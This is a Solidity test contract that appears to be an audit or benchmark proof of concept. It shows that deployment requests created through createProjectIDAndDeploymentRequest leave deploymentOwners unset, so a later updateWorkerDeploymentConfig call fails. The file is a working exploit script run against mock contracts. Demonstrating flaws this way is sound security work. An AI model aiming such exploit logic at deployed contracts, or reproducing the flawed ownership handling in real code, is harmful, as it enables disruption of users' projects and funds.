// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L11_r1 is ExhibitHarness {
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant USER = address(0xCAFE);
    address internal constant ATTACKER = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        bytes4 sel = bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)"));

        // Control: request created via createAgentWithToken records deploymentOwners
        bytes32 pidA = bytes32(uint256(0xA1));
        vm.prank(USER);
        bytes32 ridA = blueprint.createAgentWithToken(pidA, "propA", WORKER, "urlA", address(mockToken));

        bytes memory dataA = abi.encodeWithSelector(sel, address(mockToken), pidA, ridA, "cfgA");
        vm.prank(USER);
        bool okBefore = _probe("updateConfig", address(blueprint), dataA);
        assertTrue(okBefore, "control update should succeed");

        // Attack: create request via createProjectIDAndDeploymentRequest (owner unset)
        bytes32 pidB = bytes32(uint256(0xB2));
        vm.prank(ATTACKER);
        bytes32 ridB = blueprint.createProjectIDAndDeploymentRequest(pidB, "propB", "urlB");

        // Worker picks up the request so update is otherwise permitted
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pidB, ridB);

        bytes memory dataB = abi.encodeWithSelector(sel, address(mockToken), pidB, ridB, "cfgB");
        vm.prank(ATTACKER);
        bool okAfter = _probe("updateConfig", address(blueprint), dataB);
        assertFalse(okAfter, "vulnerable: update should fail due to unset deploymentOwners");
    }
}
